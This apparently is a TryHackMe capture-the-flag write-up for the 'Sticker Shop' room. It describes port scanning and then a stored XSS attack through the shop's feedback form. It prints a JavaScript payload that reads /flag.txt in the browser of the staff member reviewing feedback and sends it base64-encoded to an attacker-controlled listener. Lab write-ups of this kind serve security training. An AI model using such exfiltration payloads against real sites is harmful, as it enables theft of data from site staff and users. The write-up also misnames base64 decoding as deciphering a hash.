
# THM-The Sticker Shop

![image.png](https://prod-files-secure.s3.us-west-2.amazonaws.com/b94d6406-ea85-4762-90e9-7cb1d60963a9/1f139f05-d98e-440e-a1fc-3ed2d915c143/image.png)

Can you gain access to the Sticker shops flag?

## Recon

Starting off with some simple port scanning we fine two open ports.  Port 22 is running an SSH server and port 8080 is running a Python Werkzeug server.

![image.png](https://prod-files-secure.s3.us-west-2.amazonaws.com/b94d6406-ea85-4762-90e9-7cb1d60963a9/e64dbbaa-b2b1-4c6b-acbf-47f1a9816435/image.png)

Typing the IP address and port specification brings us to the sticker shop’s main page

![image.png](https://prod-files-secure.s3.us-west-2.amazonaws.com/b94d6406-ea85-4762-90e9-7cb1d60963a9/c1a6edca-51cd-4399-b14d-3ea011459bd1/image.png)

## Browsing the page

Your local sticker shop has finally developed its own webpage. They do not have too much experience regarding web development, so they decided to develop and host everything on the same computer that they use for browsing the internet and looking at customer feedback. Smart move!

Can you read the flag at **`http://10.10.157.20:8080/flag.txt`**?

when trying to access the Flag page we are met with a 401 Unauthorized error

![image.png](https://prod-files-secure.s3.us-west-2.amazonaws.com/b94d6406-ea85-4762-90e9-7cb1d60963a9/cfb2ada7-977a-42d1-98b9-c2fecf387a28/image.png)

when taking a step back to the main index page we find a Feedback button. We can use this for a XSS attack

![image.png](https://prod-files-secure.s3.us-west-2.amazonaws.com/b94d6406-ea85-4762-90e9-7cb1d60963a9/98c9a11a-6838-4e4f-972a-3c0733cd0485/image.png)

lets first see if we can a response.

```python
<img src='http://10.10.186.19:8081'>
```

![image.png](https://prod-files-secure.s3.us-west-2.amazonaws.com/b94d6406-ea85-4762-90e9-7cb1d60963a9/f7b6ac6f-4505-403a-93e9-c57d4a83cb19/image.png)

![image.png](https://prod-files-secure.s3.us-west-2.amazonaws.com/b94d6406-ea85-4762-90e9-7cb1d60963a9/e5cca8f1-56dd-48ae-ad04-1e52085737a3/image.png)

After getting a response lets use our XSS to focus for the flag.txt

```python
<script>
fetch("/flag.txt", {method:'GET',mode:'no-cors',credentials:'same-origin'})
  .then(response => response.text())
  .then(text => { 
    fetch('http://10.10.186.19:8081/' + btoa(text), {mode:'no-cors'}); 
  });
</script>
```

![image.png](https://prod-files-secure.s3.us-west-2.amazonaws.com/b94d6406-ea85-4762-90e9-7cb1d60963a9/33124466-0b20-4978-b424-ec0ef40d4e84/image.png)

Checking the terminal again we will see that we have found a GET command.

![image.png](https://prod-files-secure.s3.us-west-2.amazonaws.com/b94d6406-ea85-4762-90e9-7cb1d60963a9/dcdd6505-5931-461d-8724-3e846392c7fd/image.png)

Lets decipher the hash on the message.

![image.png](https://prod-files-secure.s3.us-west-2.amazonaws.com/b94d6406-ea85-4762-90e9-7cb1d60963a9/6487672a-8c39-4701-b826-2128b8c10d22/image.png)

Congrats you have now obtained the flag to the room!!!






































